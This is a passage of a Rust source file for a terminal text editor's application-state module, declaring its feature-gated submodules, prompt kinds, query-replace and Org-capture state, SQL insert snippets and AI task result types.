//! Application state and event handling.

#![cfg_attr(
    not(test),
    deny(
        clippy::arithmetic_side_effects,
        clippy::integer_division,
        clippy::modulo_arithmetic,
        clippy::as_conversions,
        clippy::indexing_slicing,
        clippy::string_slice
    )
)]

mod accessibility;
#[cfg(feature = "ai")]
mod acp;
#[cfg(feature = "ai")]
mod ai;
#[cfg(not(feature = "ai"))]
mod ai_off;
pub(crate) mod bookmarks;
mod code_lens;
mod code_owners;
mod command_palette;
#[cfg(feature = "git")]
mod commit_cleanup;
mod compare;
mod completion;
mod coverage;
#[cfg(feature = "cowork")]
mod cowork;
#[cfg(not(feature = "cowork"))]
mod cowork_off;
mod crash_report;
#[cfg(feature = "sql")]
mod db;
#[cfg(not(feature = "sql"))]
mod db_off;
mod diff_tool;
mod dir_edit;
mod doc_links;
mod edit_plan;
mod event_loop;
mod ex_substitute;
mod fhir;
#[cfg(feature = "http")]
mod fhir_http;
#[cfg(not(feature = "http"))]
mod fhir_http_off;
mod file_index;
mod focus;
mod ghost;
mod git_refresh;
#[cfg(feature = "ai-agents")]
mod native_agents;
#[cfg(test)]
mod replace_message_tests;
#[cfg(test)]
mod save_buffer_tests;
mod test_panel;
#[cfg(test)]
mod unsaved_tests;
#[cfg(test)]
mod user_dictionary_tests;
use crate::geo::{Geo, later};
#[cfg(feature = "cowork")]
use cowork as cowork_state;
#[cfg(not(feature = "cowork"))]
use cowork_off as cowork_state;
#[cfg(feature = "git")]
mod changelists;
mod cmake;
mod file_browser_input;
#[cfg(feature = "git")]
mod git;
#[cfg(feature = "git")]
mod git_fetch;
#[cfg(feature = "git")]
mod git_graph;
#[cfg(feature = "git")]
mod git_merge;
#[cfg(not(feature = "git"))]
mod git_off;
#[cfg(feature = "git")]
mod git_rebase;
#[cfg(feature = "git")]
mod git_review;
#[cfg(feature = "git")]
mod git_stash_worktree;
mod helix;
mod hierarchy;
mod hit;
mod hl7;
mod hot_exit;
#[cfg(feature = "http")]
mod http;
#[cfg(not(feature = "http"))]
mod http_off;
mod ide_parity;
pub(crate) mod im;
#[cfg(feature = "matrix")]
mod im_matrix;
#[cfg(feature = "im")]
mod im_net;
#[cfg(not(feature = "im"))]
mod im_off;
pub(crate) mod im_threads;
mod info_panels;
#[cfg(feature = "git")]
mod inline_blame;
mod inline_diagnostics;
mod insert_tools;
#[cfg(feature = "jj")]
mod jj;
#[cfg(feature = "jupyter")]
mod jupyter;
#[cfg(not(feature = "jupyter"))]
mod jupyter_off;
mod memory;
mod menu_pointer;
pub(crate) mod notebook;
mod workspace_search_input;
mod workspace_search_job;
#[cfg(feature = "jupyter")]
use jupyter as jupyter_state;
#[cfg(not(feature = "jupyter"))]
use jupyter_off as jupyter_state;
pub(crate) mod chooser;
mod debug_panel;
mod debug_target;
mod dependencies;
pub(crate) mod edit_surface;
pub(crate) mod info_panel;
mod keymap;
mod overlays;
use chooser::ChooserSlot;
use edit_surface::EditSlot;
pub(crate) use file_index::FileIndexState;
use info_panel::InfoSlot;
pub(crate) use overlays::OverlayId;
use replace_guard::{ReplaceReview, ReviewOrigin};
/// Shared helpers of the coverage tests (builders, keys, temp dirs); not feature-gated
/// because tests of ungated modules use them.
#[cfg(test)]
#[path = "app/tests_cov4.rs"]
pub(crate) mod cov4;
#[cfg(test)]
#[path = "app/tests_cov5.rs"]
mod cov5;
#[cfg(test)]
#[path = "app/tests_cov6.rs"]
mod cov6;
mod enclosing_symbol;
mod large_file;
mod lsp_dap;
mod lsp_file_ops;
mod lsp_status;
mod modal;
mod multi_cursor;
#[cfg(feature = "oc")]
mod oc;
#[cfg(not(feature = "oc"))]
mod oc_off;
mod org;
mod org_table;
pub(crate) mod pdf;
mod picker_panels;
mod pipe;
mod prettier;
mod project_env;
mod project_settings;
#[cfg(feature = "tasks")]
mod remote_pick;
mod remote_search;
mod remote_session;
mod replace_guard;
mod roam;
#[cfg(feature = "script")]
mod scripts;
#[cfg(not(feature = "script"))]
mod scripts_off;
mod semantic_tokens;
mod session;
mod snippet_vars;
mod structural_replace;
#[cfg(test)]
#[path = "app/tests_t932_welcome_quit.rs"]
mod t932_welcome_quit;
mod task_problems;
#[cfg(feature = "terminal")]
mod terminal;
#[cfg(not(feature = "terminal"))]
mod terminal_off;
mod textobjects;
mod trust;
mod tutor;
mod undo_tree;
mod whats_new;
mod workspace_edit;

use std::collections::VecDeque;
use std::ops::ControlFlow;
use std::path::{Path, PathBuf};

use crate::editor_core::actions::{
    Copy as CopyAction, Cut as CutAction, Paste as PasteAction, Redo as RedoAction, ToggleComment,
    Undo as UndoAction,
};
use crate::editor_core::selection::Selection;
use vix_input::{KeyCode, KeyEvent, MouseButton, MouseEvent, MouseEventKind};
// Only this module's own `#[cfg(test)]` unit tests build `KeyModifiers` chords
// directly now; the keymap-dispatch code that used to need it crate-wide moved
// to `app::keymap` (T141).
use include_dir::{Dir, include_dir};
use ratatui::layout::Rect;
#[cfg(feature = "image")]
use ratatui_image::picker::Picker as ImagePicker;
#[cfg(any(test, feature = "terminal"))]
use vix_input::KeyModifiers;

/// Stand-in for the terminal-graphics picker in a build without the `image`
/// feature; never constructed, so `App::picker` stays `None`.
#[cfg(not(feature = "image"))]
pub enum ImagePicker {}
use crate::workspace_search::tool::ToolQuery;
use regex::Regex;

use crate::editor::{Editor, SEARCH_MARK, SplitDir, Tab, is_image_path, is_pdf_path};
use crate::explorer::Explorer;
use crate::lsp::HierarchyDirection;
use crate::lsp_core::file_ops::{FileOp, FileOpItem};
use crate::menu::Menu;
use crate::messages::{Level, Messages};
use crate::palette::{self, Palette};
use crate::search::{Field, Flags as SearchFlags, Scope, SearchBar};
use crate::settings::Settings;
use crate::workspace_search::{Flags as WorkspaceFlags, Hit, WgrepBaseline, WorkspaceSearch};

/// The repo's `themes/` directory, embedded into the binary so its themes are
/// available in the chooser without the user installing anything.
static BUNDLED_THEMES: Dir<'static> = include_dir!("$CARGO_MANIFEST_DIR/themes");

/// Parse every bundled `*.json` theme. Malformed files are skipped.
fn bundled_themes() -> Vec<crate::theme::CustomTheme> {
    BUNDLED_THEMES
        .files()
        .filter(|f| f.path().extension().and_then(|e| e.to_str()) == Some("json"))
        .filter_map(|f| f.contents_utf8().and_then(crate::theme_model::parse_theme))
        // Plus the themes generated from base16 palettes (see `crate::base16`).
        .chain(crate::base16::themes())
        .collect()
}

/// Which dock is being resized by an in-progress edge drag.
#[derive(Clone, Copy, PartialEq, Eq)]
enum DockResize {
    /// The left dock (explorer); drag its right edge.
    Left,
    /// The right dock (messages); drag its left edge.
    Right,
    /// The bottom dock; drag its top edge.
    Bottom,
}

/// Which view's horizontal scrollbar is being dragged.
#[derive(Clone, Copy, PartialEq, Eq)]
enum HBar {
    /// The center editor.
    Editor,
    /// The file explorer (left dock).
    Explorer,
    /// The message drawer (right dock).
    Messages,
    /// The bottom dock.
    Bottom,
}

/// Which pane currently has keyboard focus.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
#[non_exhaustive]
pub enum Focus {
    /// The center editor.
    Editor,
    /// The left file explorer.
    Explorer,
    /// The right message drawer.
    Messages,
    /// The bottom dock (log/output/data panel).
    BottomDock,
    /// The IM dock panel (T752).
    Im,
    /// The Debug panel (T617).
    Debug,
}

/// Which kind of single-line prompt is open.
#[derive(Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum PromptKind {
    /// Open-file prompt.
    Open,
    /// A file to open in the Large File Viewer (T733).
    OpenLargeFile,
    /// A remote name to open (`ssh://…` or `/ssh:…`, T713).
    OpenRemote,
    /// Save-as prompt.
    SaveAs,
    /// Rename the active file (input seeded with its current name).
    Rename,
    /// Run a shell command, streaming its output to the bottom dock.
    RunCommand,
    /// Cowork (T695): the address to host a session on.
    CoworkHost,
    /// Cowork (T695): the invite string to join with.
    CoworkJoin,
    /// Cowork (T695): a guest number and permission level.
    CoworkPermission,
    /// Cowork (T695): the host's answer to a guest that wants to join.
    CoworkConsent,
    /// Cowork (T693): which participant to follow (empty stops).
    CoworkFollow,
    /// Cowork (T756): which guest to mute or unmute in the session chat.
    CoworkMute,
    /// Cowork (T756): which guest to remove from the session.
    CoworkRemove,
    /// Pipe the selection (or buffer) through a shell command, replacing it
    /// with the output (T659).
    PipeSelection,
    /// A regex whose matches inside the current selections become the new
    /// carets (`edit.select_regex_in_selection`, T622).
    SelectRegexInSelection,
    /// Pipe the selection (or buffer) through a shell command, inserting the
    /// output at the cursor (T659).
    InsertCommandOutput,
    /// Search the workspace, listing hits in the bottom dock (click-to-jump).
    SearchToDock,
    /// Enter a git commit message for the staged changes.
    GitCommit,
    /// Enter a name for a new topic branch to create and switch to.
    GitNewBranch,
    /// Enter a repository URL to clone into the workspace.
    GitClone,
    /// Enter a description for the current branch (`git branch --edit-description`).
    GitEditDescription,
    /// Enter the name of a branch to delete (`git branch --delete`).
    GitDeleteBranch,
    /// Enter a regex to search the repository with `git grep`.
    GitGrep,
    /// Enter a label for a Local History snapshot of the active buffer (T720).
    LocalHistoryLabel,
    /// Enter a revision (branch, tag, or commit-ish) to open the active
    /// file's content at, in a read-only tab (T207).
    GitOpenAtRevision,
    /// Enter a revision range to review as one multi-file diff (T665).
    GitReview,
    /// Enter the comment for the review line under the cursor (T665).
    GitReviewComment,
    /// Enter a path for a new linked worktree (`git worktree add`, T634).
    GitWorktreeAdd,
    /// Enter the base for an interactive rebase (`git rebase -i`, T633).
    GitRebaseBase,
    /// Enter a new message for the highlighted commit in the interactive
    /// rebase overlay (its `reword`, T633).
    GitRebaseReword,
    /// Enter the branch (or revision) to cherry-pick a commit from (T633).
    GitCherryPickFrom,
    /// Enter a query to search symbols across the project (LSP workspace/symbol).
    WorkspaceSymbol,
    /// Enter a free-text instruction for the AI to apply to the selection
    /// (T125's "Edit selection with instruction") — the target range was
    /// captured in `ai_instruction_target` when this prompt was opened.
    AiInstruction,
    /// Enter a prompt to send the running ACP agent (**AI → Prompt Agent…**, T635).
    AcpPrompt,
    /// Pick which configured agent **AI → Start Agent** runs (T635): a
    /// 1-based number into `ai_agents`.
    AcpAgent,
    /// Answer an ACP agent's permission request: `y` allows once, anything
    /// else (or Esc) denies (T635).
    AcpPermission,
    /// Enter the new name for the symbol under the cursor (LSP rename).
    LspRename,
    /// Enter replacement text for the cursor's linked-editing ranges (LSP).
    LinkedEdit,
    /// Enter the file-explorer "include" path regex filter.
    ExplorerInclude,
    /// Enter the file-explorer "exclude" path regex filter.
    ExplorerExclude,
    /// Enter a file path to compare the active buffer against (diff overlay).
    CompareFile,
    /// Enter a room to join (**IM → Join Room…**, T752).
    ImJoin,
    /// Enter a nick to message (**IM → Direct Message…**, T752).
    ImDirect,
    /// Enter a comment for the anchored thread at the cursor
    /// (**IM → Comment on Line…**, T753).
    ImComment,
    /// Enter a file path whose contents to insert at the cursor.
    InsertFile,
    /// Enter a coverage report (LCOV or Cobertura XML) path to load for the
    /// coverage gutter (T210). Pre-filled from the `coverage_path` setting.
    LoadCoverageFile,
    /// Enter a path to write a settings bundle to (T555).
    ExportSettings,
    /// Enter a path to read a settings bundle from (T555).
    ImportSettings,
    /// Enter a structural search pattern (T201: `$X`/`$$X` holes).
    StructuralPattern,
    /// Enter the replacement template for a structural search pattern
    /// already compiled and waiting in `App::pending_structural` (T201).
    StructuralReplacement,
    /// Enter a FHIR interaction line: `read Patient/1`, `search Patient
    /// name=smith`, … (T684).
    FhirRequest,
    /// Confirm/edit a resolved `project.*` lifecycle command before running
    /// it (`App::pending_project_command` carries which slot and, for the
    /// subproject family, which directory).
    ProjectCommand,
    /// Enter a `YYYY-MM-DD` date to set the headline's `SCHEDULED:` entry.
    OrgSchedule,
    /// Enter a `YYYY-MM-DD` date to set the headline's `DEADLINE:` entry.
    OrgDeadline,
    /// Enter text for an Org sparse tree: subtrees not containing it fold.
    OrgSparseMatch,
    /// Enter the target of an Org link to insert (`[[target][description]]`).
    OrgLinkTarget,
    /// Enter the description of the Org link being inserted (empty for a bare
    /// `[[target]]` link).
    OrgLinkDesc,
    /// Enter the headline's tags (colon/comma/space separated; empty clears).
    OrgSetTags,
    /// Enter `NAME VALUE` for a property to set in the headline's drawer.
    OrgSetProperty,
    /// Enter `<column> [a|n|t] [r]` to sort the table at the cursor
    /// (`org-table-sort-lines` / `C-c ^`).
    OrgTableSort,
    /// Enter a property name for a new Column View column, inserted before
    /// the current column (`S-M-Right` inside the Column View overlay).
    OrgColumnsInsertColumn,
    /// Enter the `:id` scope for a new `#+BEGIN: columnview` dynamic block
    /// (`org.columns.insert_dblock`); empty defaults to `local`.
    OrgColumnsInsertDblock,
    /// Enter a name to save the just-recorded keyboard macro under.
    SaveMacro,
    /// Enter an expression to evaluate in the debugger (REPL).
    DebugRepl,
    /// Enter an expression to add as a debugger watch.
    DebugWatch,
    /// Run → Edit Breakpoint… step 1 (T617): the breakpoint's condition.
    DebugBreakpointCondition,
    /// Run → Edit Breakpoint… step 2 (T617): its hit condition.
    DebugBreakpointHit,
    /// Run → Edit Breakpoint… step 3 (T617): its log message.
    DebugBreakpointLog,
    /// A new value for the Debug panel's highlighted variable (T617).
    DebugSetVariable,
    /// Run → Function Breakpoint… (T617): the function name to toggle.
    DebugFunctionBreakpoint,
    /// Run → Instruction Breakpoint… (T617): the memory reference to toggle.
    DebugInstructionBreakpoint,
    /// Answer one step of an in-progress Org-capture wizard: a `%^{}` field
    /// prompt, or (once every field is answered) the tag prompt.
    OrgCaptureField,
    /// Review/edit a capture's expanded template (multiline; Alt+Enter =
    /// newline) before filing it — skipped when the template sets
    /// `immediate_finish`.
    OrgCaptureReview,
    /// Enter a closing note (multiline; Alt+Enter = newline) while marking the
    /// headline at the cursor DONE (`C-u C-c C-t`).
    OrgCloseNote,
    /// Enter a tags/property match query for the Org agenda match view.
    OrgAgendaMatch,
    /// Enter keywords for the Org agenda text-search view.
    OrgAgendaSearch,
    /// Org-roam: find or create a node by title.
    RoamFind,
    /// Org-roam: insert a link to a node (found or created) by title.
    RoamInsert,
    /// Org-roam: capture a new node by title.
    RoamCapture,
    /// Org-roam: capture an entry into today's daily note.
    RoamDailyCapture,
    /// Org-roam: open the daily note for an entered `YYYY-MM-DD` date.
    RoamDailyDate,
    /// Org-roam: add a `#+filetags:` tag to the current node.
    RoamTag,
    /// Org-roam: add a `:ROAM_ALIASES:` alias to the current node.
    RoamAlias,
    /// Org-roam: add a `:ROAM_REFS:` ref (URL / cite key) to the current node.
    RoamRef,
    /// Org-node: insert a `#+transclude:` directive for a node (found or created).
    NodeTransclusion,
    /// Open a workspace from a `.vix-workspace` file path.
    WorkspaceOpen,
    /// Save the current workspace into a `.vix-workspace` file path.
    WorkspaceSave,
    /// Add a folder (by path) to the current workspace.
    WorkspaceAddFolder,
    /// Jump to the Nth paragraph (Go → Paragraph → Number).
    GotoParagraph,
    /// Jump to the Nth section (Go → Section → Number).
    GotoSection,
    /// Jump to the Nth sentence (Go → Sentence → Number).
    GotoSentence,
    /// Jump to the Nth word (Go → Word → Number).
    GotoWord,
    /// Jump to a percentage through the file (Go → Percent).
    GotoPercent,
    /// Jump to a byte offset (Go → Byte).
    GotoByte,
    /// Jujutsu: enter a repository URL to clone (`jj git clone`).
    JjClone,
    /// Jujutsu: enter a description for the working-copy change (`jj describe`).
    JjDescribe,
    /// Jujutsu: enter a description and start a new change (`jj commit`).
    JjCommit,
    /// Jujutsu: enter the revision to edit (`jj edit`).
    JjEdit,
    /// Jujutsu: enter the destination revision to rebase onto (`jj rebase -d`).
    JjRebase,
    /// Jujutsu: enter a name for a new bookmark (`jj bookmark create`).
    JjBookmarkCreate,
    /// Jujutsu: enter the bookmark to point at the working copy (`jj bookmark set`).
    JjBookmarkSet,
    /// Jujutsu: enter the bookmark to delete (`jj bookmark delete`).
    JjBookmarkDelete,
    /// Answer a script's `prompt(message, on_submit)` request
    /// (`App::pending_script_prompt` carries which script and handler to
    /// re-invoke with the entered text; see `crates/vix-script/spec/index.md`).
    Script,
    /// Enter the new key for the keybinding editor's selected row, as a
    /// `vix-macros` token (e.g. `C-S-k`); `App::pending_rebind_action_id`
    /// carries which action it should rebind to (T204).
    RebindKey,
    /// Enter a name to save the theme editor's draft under (T202); the
    /// draft itself lives in `App::theme_editor`.
    ThemeSaveAs,
    /// Enter the expansion prefix for a new snippet captured from the
    /// current selection (T205); the captured body lives in
    /// `App::pending_snippet_body`.
    SnippetPrefixFromSelection,
    /// Enter the `host:port` to send the active HL7 message to over MLLP.
    #[cfg(feature = "http")]
    Hl7Send,
    /// The page to show in the active PDF tab (T803). Last, so no earlier
    /// variant's discriminant moves.
    PdfGoToPage,
    /// **Toggle Bookmark with Mnemonic…**: one key, `0`–`9` or `A`–`Z` (T936).
    BookmarkMnemonic,
    /// **Go to Bookmark…**: one key, a bookmark's mnemonic (T936).
    BookmarkGoto,
    /// Enter the name of a new changelist (T941). Last, so no earlier
    /// variant's discriminant moves.
    GitChangelistNew,
}

/// A single-line input prompt (open / save-as).
pub struct Prompt {
    /// Which prompt this is.
    pub kind: PromptKind,
    /// Title shown in the prompt border.
    pub title: String,
    /// Current input text.
    pub input: String,
    /// Case-sensitive matching (`Alt+C`); only used by `SearchToDock`.
    pub case_sensitive: bool,
    /// Regex matching (`Alt+R`); only used by `SearchToDock`.
    pub regex: bool,
    /// A read-only preview shown above the input. `OrgCaptureField`: the
    /// capture template in progress, with answered fields substituted, the
    /// field about to be answered marked `‹Label›`, and later ones `[Label]`.
    /// `AcpPermission` for an agent's terminal request: the whole command
    /// line, wrapped to the box, since the title is cut off at its width.
    pub preview: Option<String>,
}

impl Prompt {
    /// A prompt of `kind` with the given border `title` and empty input.
    fn new(kind: PromptKind, title: String) -> Self {
        Prompt {
            kind,
            title,
            input: String::new(),
            case_sensitive: false,
            regex: false,
            preview: None,
        }
    }

    /// Set the initial input text.
    fn with_input(mut self, input: String) -> Self {
        self.input = input;
        self
    }

    /// Attach a read-only template preview shown above the input.
    fn with_preview(mut self, preview: String) -> Self {
        self.preview = Some(preview);
        self
    }
}

/// The user's choice for the current match in a query-replace session
/// (T151: folded in from the former `vix-query` crate, whose sole consumer
/// was always this file — see `spec/find-and-replace/index.md`).
#[derive(Clone, Copy)]
pub enum Decision {
    /// Replace this match (`y`).
    Replace,
    /// Skip this match (`n`).
    Skip,
    /// Replace this and all remaining matches (`!`).
    ReplaceRest,
    /// End the session (`q`).
    Quit,
}

/// State for an in-progress interactive query-replace session (`Ctrl+Alt+R`):
/// step through matches one at a time, deciding [`Decision::Replace`] /
/// [`Decision::Skip`] / [`Decision::ReplaceRest`] / [`Decision::Quit`] for
/// each. `App` owns the buffer the matches live in and drives the session
/// through its own private `begin_query_replace`/`qr_key`/`qr_apply` methods.
pub struct QueryReplace {
    /// Compiled search pattern.
    pub re: Regex,
    /// Replacement template — already un-escaped when in regex mode, so the
    /// regex engine only has capture groups left to expand.
    pub template: String,
    /// Whether to expand `$1`/`${name}` capture references in the template.
    pub regex: bool,
    /// Character offsets `[start, end)` of the match currently highlighted.
    pub current: (usize, usize),
    /// How many replacements have been applied so far.
    pub replaced: usize,
    /// The original query text, for the prompt label.
    pub label: String,
}

/// State for an in-progress structural (T201) query-replace session,
/// stepped through exactly like [`QueryReplace`] (`y`/`n`/`!`/`q` per
/// match) but matched by a [`vix_structural_replace::Pattern`] instead of a
/// `Regex` -- a sibling struct/session rather than folding this into
/// `QueryReplace` itself, since the two matchers don't share a common shape
/// (byte-span captures vs. regex capture groups).
pub struct StructuralReplace {
    /// Compiled structural pattern.
    pub pattern: vix_structural_replace::Pattern,
    /// Replacement template (`$NAME`/`$$NAME` placeholders).
    pub template: String,
    /// Char offsets `[start, end)` of the match currently highlighted.
    pub current: (usize, usize),
    /// When set, matches outside this char range (the selection active
    /// when the session began) are never offered; its end is adjusted by
    /// each replacement's length delta so it still tracks the selection's
    /// grown/shrunk extent.
    pub bounds: Option<(usize, usize)>,
    /// How many replacements have been applied so far.
    pub replaced: usize,
    /// The original pattern text, for the prompt label.
    pub label: String,
}

/// State for an in-progress Org-capture: which template, its unanswered
/// `%^{}` field prompts, the answers collected so far, and (if the template
/// uses `%^g`/`%^G`) the tag prompt's answer.
struct PendingCapture {
    /// The template being captured.
    template: vix_org_capture::CaptureTemplate,
    /// Every `%^{}` field prompt in the template, in order.
    prompts: Vec<vix_org_capture::FieldPrompt>,
    /// Answers collected so far, in prompt order.
    answers: Vec<String>,
    /// Index of the next unanswered prompt in `prompts`.
    next: usize,
    /// Whether the template uses `%^g`/`%^G` and so needs a tag prompt.
    wants_tags: bool,
    /// The tag prompt's answer, once given.
    tags: Option<String>,
}

/// Output from a running command, streamed from its reader thread.
enum CmdMsg {
    /// One line of merged stdout/stderr.
    Line(String),
    /// The command finished with this exit code (`None` if killed/unknown).
    Done(Option<i32>),
}

/// A computed workspace-dashboard metric, sent from a background thread.
enum DashMsg {
    /// Human-readable disk usage from `du`.
    Disk(String),
    /// Recursive file count under the workspace root.
    Files(u64),
    /// Commit count reachable from HEAD.
    Commits(u64),
}

/// `PostgreSQL` `CREATE EXTENSION` snippet (Tools → Insert → SQL → Create Extension).
const SQL_CREATE_EXTENSION: &str = r#"-- Cryptographic functions: hashing, encryption, random bytes, UUIDs, password salts.
CREATE EXTENSION IF NOT EXISTS "pgcrypto";

-- Tracks execution statistics for all queries to find slow/expensive ones.
CREATE EXTENSION IF NOT EXISTS "pg_stat_statements";

-- Large Object type plus a trigger to auto-clean orphaned large objects.
CREATE EXTENSION IF NOT EXISTS "lo";

-- Hierarchical "label tree" type for fast ancestor/descendant path queries.
CREATE EXTENSION IF NOT EXISTS "ltree";

-- Multidimensional cube type for N-dimensional points and boxes.
CREATE EXTENSION IF NOT EXISTS "cube";

-- Great-circle distance between lat/long points (depends on cube).
CREATE EXTENSION IF NOT EXISTS "earthdistance";

-- Strips accents from text for accent-insensitive search (Café -> Cafe).
CREATE EXTENSION IF NOT EXISTS "unaccent";

-- Trigram similarity and matching to speed up LIKE/ILIKE and fuzzy search.
CREATE EXTENSION IF NOT EXISTS "pg_trgm";

-- Fuzzy string matching by sound and edit distance (soundex, levenshtein).
CREATE EXTENSION IF NOT EXISTS "fuzzystrmatch";

-- Table-returning functions, notably crosstab() for pivot tables.
CREATE EXTENSION IF NOT EXISTS "tablefunc";

-- Trigger helper that auto-increments an integer field from a sequence.
CREATE EXTENSION IF NOT EXISTS "autoinc";

-- Trigger helper that stamps a column with the current DB username on write.
CREATE EXTENSION IF NOT EXISTS "insert_username";

-- Trigger helper that sets a timestamp column to now() on every UPDATE.
CREATE EXTENSION IF NOT EXISTS "moddatetime";

-- UUID generators (v1/v4/v5); v4 random UUIDs for primary keys.
CREATE EXTENSION IF NOT EXISTS "uuid-ossp";

-- Triggered Change Notification: emits LISTEN/NOTIFY events on row changes.
CREATE EXTENSION IF NOT EXISTS "tcn";
"#;

/// `PostgreSQL` `CREATE TABLE` snippet (Tools → Insert → SQL → Create Table).
const SQL_CREATE_TABLE: &str = r"CREATE TABLE items (
    id INT GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    updated_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    title VARCHAR(50) NOT NULL,
    subtitle VARCHAR(50) NOT NULL
);

CREATE TRIGGER updated_at
BEFORE UPDATE ON items
FOR EACH ROW
EXECUTE FUNCTION updated_at();

CREATE INDEX items_trigram
ON items
USING GIN ((
    title
    || ' ' ||
    subtitle
) gin_trgm_ops );
";

/// A command running in a background thread, streaming into the bottom dock.
/// Backing state for the interactive Org agenda buffer: enough to map a cursor
/// line back to its source task (so `t` can cycle its TODO state on disk) and to
/// confirm the active buffer really is this agenda before acting on it.
/// Which built-in Org agenda view a buffer shows (Org manual: "Agenda Views"),
/// carrying any query so `t` can rebuild the *same* view after a task changes.
#[derive(Clone)]
enum AgendaKind {
    /// Weekly/daily agenda (`org.agenda`): dated planning lines + unscheduled
    /// TODOs.
    Weekly,
    /// Global TODO list (`org.agenda.todo`).
    Todo,
    /// Stuck projects (`org.agenda.stuck`).
    Stuck,
    /// Tags/property match (`org.agenda.match`) for the held query.
    Match(String),
    /// Text search (`org.agenda.search`) for the held query.
    Search(String),
}

/// The Org agenda currently shown in the (read-only) agenda buffer: which view it is and the
/// maps that tie each rendered line back to its source headline, so `t` and Enter can act on
/// the right item.
struct AgendaView {
    /// Which view this is, so `t` rebuilds the same one.
    kind: AgendaKind,
    /// Absolute source path + 0-based headline line for each agenda item, indexed
    /// as the view's render map refers to them.
    items: Vec<(PathBuf, usize)>,
    /// Buffer line index → index into `items`, or `None` for title/heading/blank
    /// lines (the map returned by the view's renderer).
    line_map: Vec<Option<usize>>,
    /// The rendered agenda text, compared against the active buffer to verify it
    /// is still the (read-only) agenda before `t` acts.
    rendered: String,
}

/// A shell command started from Run Command that is still executing in the background: where
/// its output arrives, how to kill it, and its label for the completion message.
struct RunningCommand {
    /// Receiver for the reader thread's output.
    rx: std::sync::mpsc::Receiver<CmdMsg>,
    /// The child process, shared so it can be reaped by the reader and killed by
    /// the app.
    child: std::sync::Arc<std::sync::Mutex<std::process::Child>>,
    /// The command line, for the completion notification.
    label: String,
    /// A private temp file the command reads, deleted when the command is
    /// done with (this is dropped) or on quit.
    temp: Option<crate::fileops::PrivateTempFile>,
}

#[cfg(feature = "ai")]
/// Result of a background AI text transform whose output replaces editor text.
enum AiMsg {
    /// The AI backend finished successfully, carrying its full reply text.
    Done(String),
    /// The AI backend failed: a CLI's non-zero exit (or dying before
    /// producing output, carrying no reason -- its stderr is discarded, so
    /// there is nothing more specific to show, matching this message's
    /// original CLI-only behavior), or an HTTP provider's error reason
    /// (T124 -- always `Some`, since an HTTP failure always has a message
    /// worth showing: a transport error, a non-JSON body, or the
    /// provider's own JSON `error` field).
    Failed(Option<String>),
}

#[cfg(feature = "ai")]
/// Which part of a buffer an AI transform replaces.
#[derive(Clone, Copy)]
enum AiTarget {
    /// Replace the whole buffer.
    Whole,
    /// Replace this character range `[start, end)`.
    Range(usize, usize),
}

#[cfg(feature = "ai")]
/// Where a finished AI task's captured output goes.
#[derive(Clone, Copy)]
enum AiDest {
    /// Replace text in tab `tab` (the whole buffer or a range).
    Replace { tab: usize, target: AiTarget },
    /// Open the result in a new editor tab.
    NewTab,
    /// Append the result to the AI chat panel transcript as an assistant turn.
    Panel,
    /// Open a reviewable accept/reject diff for tab `tab` over `target`, instead
    /// of replacing the text immediately (see [`crate::ai_diff`]).
    Diff { tab: usize, target: AiTarget },
    /// Apply the reply to the DB workbench's SQL editor (see
    /// `vix_db::Browser::apply_ai_reply`).
    #[cfg(feature = "sql")]
    Db,
    /// Open the git commit prompt pre-filled with the reply (T125's
    /// "Generate Commit Message") — fills the message box, never commits on
    /// its own; the user still reviews and presses Enter.
    #[cfg(feature = "git")]
    GitCommitMessage,
    /// Insert the reply as its own line immediately before position `at` in
    /// tab `tab` (T125's "Generate Doc Comment"). Unlike `Replace`/`Diff`,
    /// which use the reply's text exactly as `poll_ai_replace` trimmed it
    /// (right for every other dest, where a stray trailing blank line would
    /// look wrong), this guarantees exactly one trailing newline is restored
    /// before applying — otherwise the comment would run directly into the
    /// code it documents with nothing separating them.
    InsertBeforeLine { tab: usize, at: usize },
}

#[cfg(feature = "ai")]
impl AiDest {
    /// Whether the reply lands in a surface with its own inline status (the chat
    /// panel or DB workbench), so it needs no `Messages` entry.
    fn is_inline(self) -> bool {
        match self {
            AiDest::Panel => true,
            #[cfg(feature = "sql")]
            AiDest::Db => true,
            _ => false,
        }
    }
}

#[cfg(feature = "ai")]
use acp::AcpHost;
/// Stand-in for `AcpHost` in a build without the `ai` feature; never constructed.
#[cfg(not(feature = "ai"))]
enum AcpHost {}

/// Stand-in for `AiDiffState` in a build without the `ai` feature; never constructed.
#[cfg(not(feature = "ai"))]
enum AiDiffState {}

#[cfg(feature = "ai")]
/// An open AI diff review: the proposed change plus where it applies.
struct AiDiffState {
    /// The reviewable, hunk-toggleable diff.
    review: crate::ai_diff::Review,
    /// Tab the change applies to.
    tab: usize,
    /// Region of that tab the change replaces.
    target: AiTarget,
}

/// Stand-in for `AiReplace` in a build without the `ai` feature; never constructed.
#[cfg(not(feature = "ai"))]
enum AiReplace {}

#[cfg(feature = "ai")]
/// A background AI task whose captured output is applied when it finishes —
/// either replacing editor text (Annotate, Improve) or opening a new tab
/// (Summarize, Explain, Define).
struct AiReplace {
    /// Receiver for the captured result.
    rx: std::sync::mpsc::Receiver<AiMsg>,
    /// Where to put the result.
    dest: AiDest,
    /// Localized action label, for status messages.
    label: String,
}

/// An in-progress paste, processed one source at a time so a name conflict can
/// pause for an (o)verwrite / (s)kip / (c)ancel decision.
pub struct PasteOp {
    /// Destination directory.
    pub target: PathBuf,
    /// Whether this is a cut (move) rather than a copy.
    pub cut: bool,
    /// Remaining sources to process.
    pub queue: VecDeque<PathBuf>,
    /// Overwrite every conflict without asking.
    pub overwrite_all: bool,
    /// Skip every conflict without asking.
    pub skip_all: bool,
    /// The source currently awaiting a conflict decision, if any.
    pub conflict: Option<PathBuf>,
}

/// What a [`Confirm`] does when answered yes.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
#[non_exhaustive]
pub enum ConfirmKind {
    /// Delete [`Confirm::paths`] (explorer Delete).
    #[default]
    Delete,
    /// `git add -A`, then open the commit prompt (T577).
    StageAllAndCommit,
    /// Open [`Confirm::paths`] (one file) although it is above `large_file_mb` (T571).
    OpenLarge,
    /// Open [`Confirm::paths`] (one file) in the byte editor: it is binary (T571).
    OpenBinary,
    /// Open [`Confirm::paths`] (one file) in the Large File Viewer. Since T830
    /// a file past the 1 GiB ceiling opens there without asking, so Vix no
    /// longer raises this prompt; the variant stays (and still works if raised)
